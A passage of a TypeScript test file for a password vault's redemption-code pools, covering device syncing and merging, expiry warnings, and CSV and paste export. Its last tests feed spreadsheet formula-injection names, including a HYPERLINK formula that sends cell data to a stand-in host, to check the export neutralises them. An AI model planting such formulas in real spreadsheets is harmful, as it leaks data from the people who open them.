    addCodes(v, id, [{ code: "AAA111" }], NOW);
    changeCodes(v, id, ["AAA111"], { given: true, to: "Ana" }, NOW + 1);
    expect(() => changeCodes(v, id, ["AAA111"], { given: true, to: "Bob" }, NOW + 2)).toThrow("Ana got this code a moment ago");
    expect(viewAll(v.items[id]!, NOW)).toMatchObject([{ to: "Ana" }]);
  });

  it("does not make up a date when nobody told one", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, readCodeText("Code,Status,Given to\nAAA111,given,Ana\nBBB222,used,\nCCC333,free,").codes, NOW);
    changeCodes(v, id, ["CCC333"], { used: true }, NOW);
    expect(viewAll(v.items[id]!, NOW)).toMatchObject([{ to: "Ana", at: UNDATED }, { at: UNDATED, used: UNDATED }, { at: UNDATED, used: NOW }]);
    // Nor does it take that for the pace of this month.
    expect(viewPool(v.items[id]!, NOW).pool).toMatchObject({ given: 1, used: 2, month: 0 });
    expect(codesToCsv({ codes: viewAll(v.items[id]!, NOW) })).toContain("AAA111,,Given,Ana,,,\r\nBBB222,,Used,,,,\r\n");
  });

  it("an undo takes back only what it was about", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, [{ code: "AAA111" }], NOW);
    const [ana] = giveCodes(v, id, ["Ana"], NOW + 1);
    changeCodes(v, id, ["AAA111"], { free: true }, NOW + 2);
    giveCodes(v, id, ["Bob"], NOW + 3);
    changeCodes(v, id, ["AAA111"], { free: ana!.at! }, NOW + 4);
    expect(viewAll(v.items[id]!, NOW)).toMatchObject([{ to: "Bob" }]);
    // And one that comes too late hides nobody.
    changeCodes(v, id, ["AAA111"], { to: "Ana", given: ana!.at! }, NOW + 5);
    expect(viewAll(v.items[id]!, NOW)).toMatchObject([{ to: "Ana", also: [{ to: "Bob" }], twice: true }]);
  });

  it("survives an edit of its name and never loses a code to it", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, many(4).map((c) => ({ code: c })), NOW);
    V.saveItem(v, { ...v.items[id]!, title: "New name", link: "play.google.com/redeem?code={code}" }, id);
    expect(v.items[id]).toMatchObject({ title: "New name", link: "https://play.google.com/redeem?code={code}" });
    expect(v.items[id]!.codes).toHaveLength(4);
    expect(() => V.saveItem(v, { kind: "codes", title: "x", link: "not a link {code}" })).toThrow("link is not valid");
    expect(() => V.saveItem(v, { kind: "codes" })).toThrow("Give it a name");
  });

  it("has a limit and says so", () => {
    const v = vault();
    const id = pool(v);
    expect(() => addCodes(v, id, Array.from({ length: MAX_CODES + 1 }, (_, i) => ({ code: `C${i}` })), NOW)).toThrow("25,000 codes");
    expect(v.items[id]!.codes).toBeUndefined();
  });

  it("forgets codes that were taken out only when every device had time to hear of it", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, [{ code: "AAA111" }, { code: "BBB222" }], NOW);
    changeCodes(v, id, ["AAA111"], { off: true }, NOW);
    tidyCodes(v.items[id]!, NOW + 300 * DAY);
    expect(v.items[id]!.codes).toHaveLength(2);
    V.tidy(v, NOW + 401 * DAY);
    expect(v.items[id]!.codes!.map((c) => c.code)).toEqual(["BBB222"]);
  });
});

describe("codes on several devices", () => {
  afterEach(() => {
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
  });
  const kept = (gifts: Gift[] = [], rest: Partial<KeptCode> = {}): KeptCode => ({ code: "X1", gifts, ...rest });
  const ana: Gift = { at: 10, to: "Ana" };
  const both = (a: KeptCode, b: KeptCode): Code | undefined => {
    const merged = mergeCode(a, b);
    expect(JSON.stringify(mergeCode(b, a))).toBe(JSON.stringify(merged));
    // Meeting an older copy again changes nothing.
    for (const old of [a, b]) for (const again of [mergeCode(merged, old), mergeCode(old, merged)]) expect(JSON.stringify(again)).toBe(JSON.stringify(merged));
    return viewAll({ codes: [merged] }, NOW)[0];
  };

  it("keep the later change", () => {
    expect(both(kept(), kept([ana]))).toMatchObject({ state: "given", to: "Ana", at: 10 });
    expect(both(kept([ana]), kept([{ ...ana, used: 20 }]))).toMatchObject({ state: "used", used: 20 });
    expect(both(kept([ana]), kept([{ ...ana, back: true, edit: 30 }]))).toEqual({ code: "X1", state: "free" });
    expect(both(kept([ana]), kept([{ ...ana, back: true, edit: 30 }, { at: 40, to: "Dan" }]))).toEqual({ code: "X1", state: "given", to: "Dan", at: 40 });
    expect(both(kept([ana]), kept([{ at: 10, to: "Ana Pop", edit: 30 }]))).toMatchObject({ to: "Ana Pop", at: 10 });
    expect(both(kept([], { expires: "2027-05-01" }), kept([], { expires: "2027-06-01", edits: { expires: 5 } }))).toMatchObject({ expires: "2027-06-01" });
    // Two lists with two dates: the earlier one is safe.
    expect(both(kept([], { expires: "2027-05-01" }), kept([], { expires: "2027-06-01" }))).toMatchObject({ expires: "2027-05-01" });
  });

  it("never hide that two people got the same code", () => {
    expect(both(kept([ana]), kept([{ at: 12, to: "Dan" }]))).toMatchObject({ to: "Ana", at: 10, also: [{ to: "Dan", at: 12 }], twice: true });
    const three = both(kept([ana, { at: 12, to: "Dan" }]), kept([{ at: 11, to: "Eva" }]));
    expect(three).toMatchObject({ to: "Ana", also: [{ to: "Eva" }, { to: "Dan" }], twice: true });
    // Neither does a third device, which only heard that Ana used hers.
    expect(both(kept([ana, { at: 12, to: "Dan" }]), kept([{ ...ana, used: 50 }]))).toMatchObject({ state: "used", to: "Ana", also: [{ to: "Dan" }], twice: true });
    // Whoever used it is the one who has it.
    expect(both(kept([ana]), kept([{ at: 12, to: "Dan", used: 50 }]))).toMatchObject({ state: "used", to: "Dan", also: [{ to: "Ana" }] });
    // The same person twice is one person, and somebody said that these two are fine.
    expect(both(kept([ana]), kept([{ at: 12, to: "ana" }]))).toEqual({ code: "X1", state: "given", to: "Ana", at: 10 });
    const fine = [{ ...ana, fine: true as const, edit: 60 }, { at: 12, to: "Dan", fine: true as const, edit: 60 }];
    expect(both(kept(fine), kept([ana]))).toEqual({ code: "X1", state: "given", to: "Ana", at: 10, also: [{ to: "Dan", at: 12 }] });
    expect(both(kept(fine), kept([{ at: 5, to: "Fox" }]))).toMatchObject({ to: "Fox", twice: true });
  });

  it("never give a code away again that somebody used or got meanwhile", () => {
    const back: Gift = { ...ana, back: true, edit: 30 };
    // Taken back here at 30, but used there at 20.
    expect(both(kept([back]), kept([{ ...ana, used: 20 }]))).toMatchObject({ state: "used", to: "Ana", used: 20 });
    // Taken back here, given there to somebody else.
    expect(both(kept([back]), kept([{ at: 25, to: "Dan" }]))).toEqual({ code: "X1", state: "given", to: "Dan", at: 25 });
    // Taken back and given to Eva here, but Ana did use it.
    expect(both(kept([back, { at: 31, to: "Eva" }]), kept([{ ...ana, used: 20 }]))).toMatchObject({ state: "used", to: "Ana", also: [{ to: "Eva" }], twice: true });
    // Taken out of the pool here, given there.
    const out = kept([], { off: [], edits: { off: 30 } });
    expect(both(out, kept([{ at: 25, to: "Dan" }]))).toMatchObject({ state: "given", to: "Dan" });
    expect(both(kept([ana], { off: [10], edits: { off: 30 } }), kept([ana]))).toBeUndefined();
    // Renamed here later, used there: both stay.
    expect(both(kept([{ at: 10, to: "Ana Pop", edit: 30 }]), kept([{ ...ana, used: 20 }]))).toMatchObject({ to: "Ana Pop", used: 20 });
  });

  it("let a mistake be taken back", () => {
    const used = kept([{ ...ana, used: 20 }]);
    expect(both(used, kept([{ ...ana, told: 30 }]))).toEqual({ code: "X1", state: "given", to: "Ana", at: 10 });
    expect(both(used, kept([{ ...ana, back: true, edit: 30, told: 30 }]))).toEqual({ code: "X1", state: "free" });
  });

  it("join lists that grew apart, in any order", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, many(50).map((c) => ({ code: c })), NOW);
    const [a, b] = [structuredClone(v), structuredClone(v)];
    addCodes(a, id, many(60).map((c) => ({ code: c })), NOW + 1);
    addCodes(b, id, [{ code: "ZZZ999" }], NOW + 2);
    giveCodes(a, id, ["Ana", "Bob"], NOW + 3);
    giveCodes(b, id, ["Cid"], NOW + 4);
    const [x, y] = [mergeCodes(a.items[id]!.codes, b.items[id]!.codes)!, mergeCodes(b.items[id]!.codes, a.items[id]!.codes)!];
    expect(x).toEqual(y);
    expect(x).toHaveLength(61);
    expect(viewPool({ codes: x }, NOW + 5)).toMatchObject({ pool: { total: 61, given: expect.any(Number) }, people: expect.arrayContaining(["Ana", "Bob", "Cid"]) });
    expect(V.mergeVaults(a, b).items[id]!.codes).toEqual(x);
    expect(mergeCodes(undefined, x)).toBe(x);
  });

  // Three devices give, take back, mark and sync at random. Whatever happens, nobody
  // who has a code disappears, and all devices end up with the same.
  const seeded = (seed: number) => () => {
    seed = (seed + 0x6d2b79f5) | 0;
    let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 2 ** 32;
  };
  it("lose nobody in any story", () => {
    for (let seed = 1; seed <= 500; seed++) {
      const random = seeded(seed);
      const start = vault();
      const id = pool(start);
      addCodes(start, id, ["A1", "B2", "C3"].map((c) => ({ code: c })), NOW);
      const list = (v: V.Vault) => v.items[id]!.codes!;
      const devices = [start, structuredClone(start), structuredClone(start)];
      let file = structuredClone(start);
      let now = NOW;
      const out = new Map<string, string>(); // who has which code
      const used = new Set<string>();
      const names = (c: Code) => [c, ...(c.also ?? [])].map((o) => o.to!);
      for (let step = 0; step < 16; step++) {
        now += 1 + Math.floor(random() * 5);
        const at = Math.floor(random() * 3);
        const v = devices[at]!;
        const before = structuredClone(list(v));
        const all = viewAll(v.items[id]!, now);
        const one = all[Math.floor(random() * all.length)];
        const what = random();
        if (what < 0.4) {
          if (!all.some((c) => c.state === "free")) continue;
          const [given] = giveCodes(v, id, [`P${now}`], now);
          out.set(`P${now}`, given!.code);
        } else if (what < 0.55) {
          if (one?.state !== "given") continue;
          changeCodes(v, id, [one.code], { used: true }, now);
          used.add(one.code);
        } else if (what < 0.65) {
          if (one?.at === undefined) continue;
          changeCodes(v, id, [one.code], random() < 0.7 ? { free: true } : { off: true }, now);
          for (const name of names(one)) out.delete(name);
          used.delete(one.code);
        } else if (what < 0.72) {
          const shared = all.find((c) => c.twice);
          if (!shared || all.filter((c) => c.state === "free").length < shared.also!.length) continue;
          const given = settleTwice(v, id, shared.code, now);
          given.forEach((c) => out.set(c.to!, c.code));
        } else {
          file = V.mergeVaults(file, v);
          devices[at] = structuredClone(file);
        }
        const current = JSON.stringify(list(devices[at]!));
        expect(JSON.stringify(mergeCodes(before, list(devices[at]!))), `story ${seed}`).toBe(current);
      }
      const [a, b, c] = devices.map(list) as [KeptCode[], KeptCode[], KeptCode[]];
      const ends = [mergeCodes(mergeCodes(a, b), c), mergeCodes(a, mergeCodes(b, c)), mergeCodes(c, mergeCodes(b, a)), mergeCodes(mergeCodes(c, a), b)];
      expect(new Set(ends.map((e) => JSON.stringify(e))).size, `story ${seed}`).toBe(1);
      const end = viewAll({ codes: ends[0] }, now);
      for (const [name, code] of out) expect(end.filter((c) => c.code === code).flatMap(names), `story ${seed}`).toContain(name);
    }
  });

  it("find every gift again when a pool was thrown away and its list came back", () => {
    const codes = ["A1", "B2", "C3", "D4"].map((c) => ({ code: c }));
    const live = (v: V.Vault) => Object.values(v.items).filter((i) => i.codes?.length && !i.deletedAt);
    for (let seed = 1; seed <= 300; seed++) {
      const random = seeded(seed);
      const start = vault();
      addCodes(start, pool(start), codes, NOW);
      const devices = [start, structuredClone(start), structuredClone(start)];
      let file = structuredClone(start);
      let now = NOW;
      const sync = (at: number) => {
        file = V.mergeVaults(file, devices[at]!);
        V.tidy(file, now);
        devices[at] = structuredClone(file);
      };
      const out = new Map<string, string>(); // who has which code
      for (let step = 0; step < 14; step++) {
        now += 1 + Math.floor(random() * 5);
        const at = Math.floor(random() * 3);
        const v = devices[at]!;
        const what = random();
        const thrown = Object.values(v.items).find((i) => i.deletedAt);
        if (what < 0.4) {
          const from = live(v).find((i) => viewPool(i, now).pool.free);
          if (from) out.set(`P${now}`, giveCodes(v, from.id, [`P${now}`], now)[0]!.code);
        } else if (what < 0.6) {
          for (const i of live(v)) V.trashItem(v, i.id, now);
          addCodes(v, pool(v), codes, now);
        } else if (what < 0.7 && thrown) V.restoreItem(v, thrown.id, now);
        else sync(at);
        V.tidy(v, now);
      }
      for (const at of [0, 1, 2, 0, 1, 2]) sync(at);
      expect(new Set(devices.map((v) => V.fingerprint(v))).size, `story ${seed}`).toBe(1);
      const end = live(file).flatMap((i) => viewAll(i, now));
      expect(new Set(end.map((c) => c.code)).size, `story ${seed}`).toBe(end.length);
      for (const [name, code] of out) {
        const now = end.find((c) => c.code === code);
        if (now) expect([now, ...(now.also ?? [])].map((o) => o.to), `story ${seed}`).toContain(name);
      }
    }
  });
  it("give the second person a code of their own", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, [{ code: "AAA111" }], NOW);
    const other = structuredClone(v);
    giveCodes(v, id, ["Ana"], NOW + 1);
    giveCodes(other, id, ["Dan"], NOW + 2);
    const joined = V.mergeVaults(v, other);
    addCodes(joined, id, [{ code: "BBB222" }], NOW + 3);
    expect(V.viewItems(joined, NOW)[0]).toMatchObject({ issues: ["twice"], pool: { twice: 1, given: 1, free: 1 }, people: ["Ana", "Dan"] });
    const fine = structuredClone(joined);
    expect(settleTwice(joined, id, "AAA111", NOW + 4)).toMatchObject([{ code: "BBB222", to: "Dan" }]);
    expect(viewAll(joined.items[id]!, NOW)).toEqual([{ code: "AAA111", state: "given", to: "Ana", at: NOW + 1 }, { code: "BBB222", state: "given", to: "Dan", at: NOW + 4 }]);
    expect(V.viewItems(joined, NOW)[0]!.issues).not.toContain("twice");
    // Or it may stay as it is. Then both are still listed.
    changeCodes(fine, id, ["AAA111"], { settled: true }, NOW + 4);
    expect(V.viewItems(fine, NOW)[0]).toMatchObject({ issues: [], people: ["Ana", "Dan"] });
  });

  it("keep both people even when the two gave in the same millisecond", () => {
    const a = vault();
    const id = pool(a);
    addCodes(a, id, [{ code: "ONLY1" }]);
    const b = structuredClone(a);
    vi.spyOn(Date, "now").mockReturnValue(NOW);
    vi.spyOn(Math, "random").mockReturnValueOnce(0.25).mockReturnValueOnce(0.75);
    giveCodes(a, id, ["Eva"]);
    giveCodes(b, id, ["Fox"]);
    for (const v of [V.mergeVaults(a, b), V.mergeVaults(b, a)]) expect(viewAll(v.items[id]!)).toMatchObject([{ to: "Eva", also: [{ to: "Fox" }] }]);
  });

  it("make one pool out of the same list brought in twice", () => {
    const list = readCodeText(`Code,Given to\n${many(5).map((c, i) => `${c},${i ? "" : "Ana"}`).join("\n")}`).codes;
    const [pc, phone] = [vault(), vault()];
    const first = V.saveItem(pc, { kind: "codes", title: "Harbor" }, undefined, NOW).id;
    const second = V.saveItem(phone, { kind: "codes", title: "Harbor again" }, undefined, NOW + 1).id;
    addCodes(pc, first, list, NOW + 2);
    addCodes(phone, second, [...list, { code: "EXTRA1" }], NOW + 3);
    giveCodes(phone, second, ["Bob", "Cid"], NOW + 4);
    const [a, b] = [V.mergeVaults(pc, phone), V.mergeVaults(phone, pc)];
    for (const v of [a, b]) V.tidy(v, NOW + 5);
    expect(a.items).toEqual(b.items);
    const [one, two] = [viewAll(a.items[first]!, NOW), viewAll(a.items[second]!, NOW)];
    expect(one.map((c) => c.code)).toEqual(many(5).sort());
    expect(two.map((c) => c.code)).toEqual(["EXTRA1"]);
    expect([...one, ...two].flatMap((c) => c.to ?? []).sort()).toEqual(["Ana", "Bob", "Cid"]);
    expect(one.some((c) => c.twice)).toBe(false);
    // Nothing is left to do, and a pool without codes goes to the trash.
    const again = structuredClone(a);
    V.tidy(again, NOW + 6);
    expect(again.items).toEqual(a.items);
    changeCodes(a, second, ["EXTRA1"], { off: true }, NOW + 7);
    const late = V.saveItem(a, { kind: "codes", title: "Harbor once more" }, undefined, NOW + 8).id;
    a.items[late]!.codes = structuredClone(a.items[first]!.codes);
    V.tidy(a, NOW + 9);
    expect(a.items[late]!.deletedAt).toBeDefined();
    expect(a.items[first]!.deletedAt).toBeUndefined();
  });

  it("stay closed to AIs when they move into another pool", () => {
    for (const closed of [0, 1]) {
      const v = vault();
      const ids = ["Harbor", "Harbor again", "Other"].map((title, i) => V.saveItem(v, { kind: "codes", title, ...(i === closed && { noAgents: true }) }, undefined, NOW + i).id);
      for (const id of ids.slice(0, 2)) v.items[id]!.codes = many(3).map((code) => ({ code, gifts: [] }));
      v.items[ids[1]!]!.codes!.push({ code: "EXTRA1", gifts: [] });
      addCodes(v, ids[2]!, [{ code: "ELSEWHERE" }], NOW + 3);
      V.tidy(v, NOW + 5);
      expect(ids.map((id) => [viewAll(v.items[id]!, NOW).length, v.items[id]!.noAgents])).toEqual([[3, true], [1, true], [1, undefined]]);
    }
  });

  it("works through the synced file, also when both were offline", async () => {
    const github = new FakeGitHub();
    let offline = false;
    vi.stubGlobal("fetch", (...args: Parameters<typeof github.fetch>) => (offline ? Promise.reject(new TypeError("offline")) : github.fetch(...args)));
    const [pc, phone] = [device(), device()];
    await pc.engine.create(MASTER);
    const { id } = await pc.engine.addCodes({ kind: "codes", title: "Harbor app" }, [{ code: "ONLY1" }, { code: "OTHER2" }]);
    await pc.engine.connectSync("me/ctrl-vault", github.token);
    await phone.engine.join(await pc.engine.setupCode(MASTER), MASTER);
    const seen = async ({ engine }: typeof pc) => (await engine.snapshot()).items.find((i) => i.kind === "codes");
    await phone.engine.syncNow();
    expect(await seen(phone)).toMatchObject({ pool: { total: 2, free: 2 } });

    // Given on the computer, so the phone gets the other one without being told.
    const [mine] = await pc.engine.giveCodes(id, ["Ana"]);
    await pc.engine.syncNow();
    const [theirs] = await phone.engine.giveCodes(id, ["Dan"]);
    expect(theirs!.code).not.toBe(mine!.code);
    await phone.engine.syncNow();
    await pc.engine.syncNow();
    expect(await seen(pc)).toMatchObject({ pool: { free: 0, given: 2, twice: 0 } });

    // Without a network both give the last one away.
    await pc.engine.addCodes({ kind: "codes" }, [{ code: "LAST3" }], id);
    await pc.engine.syncNow();
    await phone.engine.syncNow();
    offline = true;
    await pc.engine.giveCodes(id, ["Eva"]);
    await phone.engine.giveCodes(id, ["Fox"]);
    offline = false;
    await pc.engine.syncNow();
    await phone.engine.syncNow();
    await pc.engine.syncNow();
    for (const one of [pc, phone]) expect(await seen(one)).toMatchObject({ issues: ["twice"], pool: { twice: 1 }, people: expect.arrayContaining(["Eva", "Fox"]) });
    await expect(pc.engine.settleTwice(id, "LAST3")).rejects.toThrow("No code is left");
    await pc.engine.addCodes({ kind: "codes" }, [{ code: "MORE4" }], id);
    expect(await pc.engine.settleTwice(id, "LAST3")).toMatchObject([{ code: "MORE4" }]);
    await pc.engine.syncNow();
    await phone.engine.syncNow();
    expect(await seen(phone)).toMatchObject({ issues: [], pool: { twice: 0, given: 4 } });
  });
});

describe("a pool on a device with CTRL 2.1, which knows no codes", () => {
  it("becomes a pool again after it was edited there", () => {
    const v = vault();
    const id = pool(v);
    addCodes(v, id, many(4).map((c) => ({ code: c })), NOW);
    const old = structuredClone(v);
    const [given] = giveCodes(v, id, ["Ana"], NOW + 10);
    Object.assign(old.items[id]!, { kind: "login", title: "Renamed", updatedAt: NOW + 20, edited: { ...old.items[id]!.edited, title: [NOW + 20], kind: [NOW + 20] } });
    const joined = V.mergeVaults(v, old);
    V.tidy(joined, NOW + 30);
    expect(V.viewItems(joined, NOW + 30)).toMatchObject([{ kind: "codes", title: "Renamed", pool: { total: 4, free: 3, given: 1 } }]);
    expect(joined.items[id]!.codes!.find((c) => c.code === given!.code)!.gifts).toMatchObject([{ to: "Ana" }]);
    // The old device takes that over, and both stay as they are.
    const again = V.mergeVaults(old, joined);
    V.tidy(again, NOW + 40);
    expect(again.items).toEqual(joined.items);
  });
});

describe("what a pool says", () => {
  const filled = (codes: Parameters<typeof addCodes>[2], extra?: Partial<V.Draft>) => {
    const v = vault();
    const id = pool(v, extra);
    addCodes(v, id, codes, NOW);
    return { v, id, view: () => V.viewItems(v, NOW)[0]! };
  };

  it("counts down to the day its free codes are lost", () => {
    const { v, id, view } = filled([{ code: "A1", expires: dateKey(NOW + 20 * DAY) }, { code: "B2", expires: dateKey(NOW + 90 * DAY) }]);
    expect(view()).toMatchObject({ days: 20, issues: ["wasting"], hasSecret: false });
    giveCodes(v, id, ["Ana"], NOW);
    expect(view()).toMatchObject({ days: 90, issues: [] });
    expect(JSON.stringify(view())).not.toContain("A1"); // codes stay in the vault
    expect(healthScore([view()])).toBeNull();
  });

  it("says in one sentence what expires", () => {
    const { v, id, view } = filled(many(1200).map((c) => ({ code: c, expires: dateKey(NOW + 14 * DAY) })), { title: "Harbor" });
    expect(expiryText(view())).toBe("Harbor: 1,200 codes expire in 14 days");
    giveCodes(v, id, Array(1199).fill(""), NOW);
    expect(expiryText(view())).toBe("Harbor: one code expires in 14 days");
    expect(expiryText({ title: "GitHub deploy", days: 1 })).toBe("GitHub deploy expires tomorrow");
    expect(expiryText({ title: "FortiGate", days: -8 })).toBe("FortiGate expired 8 days ago");
  });
  it("warns when few are left, but only while they are being given away", () => {
    const { v, id, view } = filled(many(40).map((c) => ({ code: c })));
    expect(view().issues).toEqual([]);
    giveCodes(v, id, Array(36).fill(""), NOW);
    expect(view()).toMatchObject({ issues: ["low"], pool: { free: 4, month: 36 } });
    expect(V.viewItems(v, NOW + 40 * DAY)[0]!.issues).toEqual([]);
  });

  it("looks ahead at the current pace", () => {
    const base = { total: 500, free: 300, given: 200, used: 0, lost: 0, twice: 0, month: 60, next: 300, pace: 2, waste: 0 };
    expect(outlook({ ...base, waste: 1100 })).toContain("about 1,100 will expire unused");
    expect(outlook(base)).toContain("last about 5 months");
    expect(outlook({ ...base, pace: 10 })).toContain("last about 4 weeks");
    expect(outlook({ ...base, pace: 0, waste: 0 })).toBeUndefined();
    // 60 in the last 30 days are 2 a day: 200 in 100 days.
    const { v, id, view } = filled(many(380).map((c) => ({ code: c, expires: dateKey(NOW + 100 * DAY) })));
    giveCodes(v, id, Array(20).fill(""), NOW - 40 * DAY);
    giveCodes(v, id, Array(60).fill(""), NOW - 10 * DAY);
    expect(view().pool).toMatchObject({ free: 300, next: 300, month: 60, pace: 2, waste: 100 });
  });

  it("does not guess in the first week, and counts only the days since the first code", () => {
    const at = (days: number) => {
      const { v, id, view } = filled(many(300).map((c) => ({ code: c, expires: dateKey(NOW + 100 * DAY) })));
      markCodes(v, id, [{ code: many(300)[0]!, at: UNDATED }]); // given at some time, which says nothing about the pace
      giveCodes(v, id, Array(40).fill(""), NOW - days * DAY);
      return view().pool;
    };
    expect(at(3)).toMatchObject({ month: 40, pace: 0, waste: 0 });
    expect(at(10)).toMatchObject({ month: 40, pace: 4, waste: 0 });
    expect(outlook(at(3)!)).toBeUndefined();
  });

  it("tells codes of different dates apart", () => {
    const { v, id, view } = filled(many(520).map((c, i) => ({ code: c, expires: dateKey(NOW + (i < 63 ? 1 : 160) * DAY) })), { title: "Harbor" });
    giveCodes(v, id, Array(60).fill(""), NOW - 10 * DAY);
    expect(expiryText(view())).toBe("Harbor: 3 codes expire tomorrow");
    // 6 a day: all of these 3 go out in time, and all of the others.
    expect(view().pool).toMatchObject({ free: 460, next: 3, pace: 6, waste: 0 });
    giveCodes(v, id, Array(3).fill(""), NOW);
    expect(view()).toMatchObject({ days: 160, pool: { free: 457, next: 457 } });
  });

  it("writes the message for a person", () => {
    const link = apple("{code}");
    const c: Code = { code: "A B/1", state: "given", to: "Ana", expires: "2027-06-30" };
    expect(linkFor({ link }, c)).toBe(apple("A%20B%2F1"));
    expect(linkFor({ link }, { ...c, link: "https://own.example/x" })).toBe("https://own.example/x");
    expect(messageFor({}, c)).toBe("A B/1");
    expect(messageFor({ link }, c)).toBe(apple("A%20B%2F1"));
    expect(messageFor({ link: "https://shop.example/redeem" }, c)).toBe("A B/1\nhttps://shop.example/redeem");
    const message = "Hi {name}! Your month: {link} (code {code}).";
    expect(messageFor({ link, message }, c)).toBe(`Hi Ana! Your month: ${apple("A%20B%2F1")} (code A B/1).`);
    expect(messageFor({ link, message }, { code: "X$&1", state: "free" })).toBe(`Hi! Your month: ${apple("X%24%261")} (code X$&1).`);
    expect(messageFor({ message: "Until {date}: {link}" }, c)).toContain("2027");
  });

  it("leaves as a table and comes back the same", () => {
    const { v, id } = filled(many(6).map((c) => ({ code: c, expires: "2027-06-30" })), { link: apple("{code}") });
    changeCodes(v, id, [code(1)], { to: "Pop, Ana", used: true }, NOW);
    changeCodes(v, id, [code(2)], { to: "Dan" }, NOW);
    changeCodes(v, id, [code(3)], { off: true }, NOW);
    const csv = codesToCsv({ link: v.items[id]!.link, codes: viewAll(v.items[id]!, NOW) });
    expect(csv.split("\r\n")[0]).toBe("Code,Link,Status,Given to,Given on,Used on,Expires");
    const back = readCodeText(csv);
    expect(back.link).toBe(apple("{code}"));
    expect(back.codes).toHaveLength(5);
    expect(back.codes.find((c) => c.code === code(1))).toEqual({ code: code(1), to: "Pop, Ana", at: NOW, used: NOW, expires: "2027-06-30" });
    expect(back.codes.find((c) => c.code === code(2))).toEqual({ code: code(2), to: "Dan", at: NOW, expires: "2027-06-30" });
    expect(back.codes.find((c) => c.code === code(4))).toEqual({ code: code(4), expires: "2027-06-30" });
  });

  // Whoever sends a list chooses the names in it. Excel splits at a comma or, where numbers have one,
  // at a semicolon, and there a quote counts only where a cell begins. So a new line in a name is a
  // new row, and at a comma the cell goes on. What is a formula here was tried in Excel.
  it("holds nothing that a spreadsheet would calculate, and comes back as it was", () => {
    const table = (names: string[]) => {
      const { v, id } = filled(many(names.length).map((c) => ({ code: c })));
      giveCodes(v, id, names, NOW);
      return codesToCsv({ codes: viewAll(v.items[id]!, NOW) });
    };
    const cells = (csv: string, by: string) =>
      csv.trim().split(by === "," ? "\r\n" : /\r\n|\n|\r/).flatMap((row) => [...row.matchAll(new RegExp(`(?:^|${by})("(?:[^"]|"")*"[^${by}]*|[^${by}]*)`, "g"))].map(([, cell = ""]) => cell.replace(/^"((?:[^"]|"")*)"/, (_, inside: string) => inside.replaceAll('""', '"'))));
    const odd = ['=HYPERLINK("https://somewhere.example/?c="&A3,"Prize")', "@SUM(A1)", "+A1", "-A1+2", "\uff1d1+1", "\uff20SUM(A1)", "\uff0b1+A1", "\uff0d1+A1", "Ana;=1+1", "Ana; =1+1;x", 'Ana;=HYPERLINK("https://somewhere.example/")', "Ana;+A1", "Ana; @ana_pop", "Ana\n=1+1", "Ana\n\n =1+1", "Ana;-\n@A1", '"=1+1', '""=1+1', 'Ana;"=1+1;"', 'Ana; "=1+1";x', 'Ana\n"=1+1;', 'Ana;""+A1;', "-\n1+SUM(A1)", "-(\nSUM(A1))", "+1 \n*A1", "- 1\n&A1", "+40712345678\n+40712345679"];
    const plain = ["Ana", "+44 7700 900678", "+44 7700 900678; Ana", 'Ana; "the first"', "ana.pop@mail.example", "Ana-Maria (shop)", "O'Neil", 'Ana "the first"', "Ana, Bucharest", "Ana; 'the first'", "Ana;'t Hooft", "Ana\nPop", "Ana;\tPop", "+44 7700 900678; -", "Ana\n-\nPop", "Ana\n+44 7700 900678\nBucharest"];
    const csv = table([...odd, ...plain]);
    const end = /"?(?:,[\d-]*){3}$/; // at a semicolon the dates of CTRL that follow are in the same cell
    for (const by of [",", ";"]) expect(cells(csv, by).map((cell) => cell.replace(end, "")).filter((cell) => /^\s*[=@\uff1d\uff20]|^\s*[+\uff0b\uff0d-](?![\d\s()./-]*(;|$))/.test(cell)), by).toEqual([]);
    for (const name of plain) expect(cells(csv, ","), name).toContain(name);
    expect(new Set(readCodeText(csv).codes.map(({ to }) => to))).toEqual(new Set([...odd, ...plain]));
    // It leaves out every NUL, and begins with what is behind it.
    for (const name of ["\0=1+1", "=\x001+1", '\0"\0=1+1"', "\0Ana;\0=1+1"]) expect(table([name]), name).toBe(table([name.replaceAll("\0", "")]));
  });

  it("pastes as nothing that a spreadsheet would calculate", () => {
    const text = (...names: string[]) => {
      const { v, id } = filled(many(names.length).map((c) => ({ code: c })), { link: "https://example.com/{code}" });
      return codesToPaste(v.items[id]!, giveCodes(v, id, names, NOW));
    };
    const paste = (...names: string[]) => text(...names).split("\n").map((row) => row.split("\t").slice(0, -1).join("\t"));
    expect(paste('=HYPERLINK("https://somewhere.example/?c="&B2,"Prize")', "@SUM(A1)", "\uff1d1+1", "+A1", "Ana\t=1+1", "Ana;=1+1")).toEqual(['\'=HYPERLINK("https://somewhere.example/?c="&B2,"Prize")', "'@SUM(A1)", "'\uff1d1+1", "'+A1", "Ana\t'=1+1", "Ana;'=1+1"]);
    // It takes away the quotes that a cell begins with, and that cell goes on until the next one, also with
    // the names of others. Without a quote a new line is a new cell.
    expect(paste('"-', '&SUM(A1)"', '"+44 7700 900678"')).toEqual(['\'"-', '&SUM(A1)"', '\'"+44 7700 900678"']);
    expect(text('"+\n1+A1"', "-\n1+A1", "@ana\n=A1", "Ana").replace(/\thttps:\S+/g, "")).toBe('\'"+\n1+A1"\n\'-\n1+A1\n\'@ana\n\'=A1\nAna');
    expect(paste('"=1+1"', '""=1+1', 'Ana\t "=1+1"', '"Ana" Pop')).toEqual(['\'"=1+1"', '\'""=1+1', 'Ana\t\' "=1+1"', '"Ana" Pop']);
    const plain = ["Ana", "@ana_pop", "+44 7700 900678", "Ana\tana@mail.example", "O'Neil", ""];
    expect(paste(...plain)).toEqual(plain);
    // A code can come from such a list as well. For one person there is no table, and it stays what it is.
    const given = (...names: string[]) => {
      const { v, id } = filled(["=NOW()", "-A1b2", "@SUM(A1)", "AAA111"].map((c) => ({ code: c })));
      return codesToPaste(v.items[id]!, giveCodes(v, id, names, NOW)).split("\n").map((row) => row.split("\t").at(-1)).sort();
    };
    expect(given("Ana", "Dan", "Eva", "Radu")).toEqual(["'-A1b2", "'=NOW()", "'@SUM(A1)", "AAA111"]);
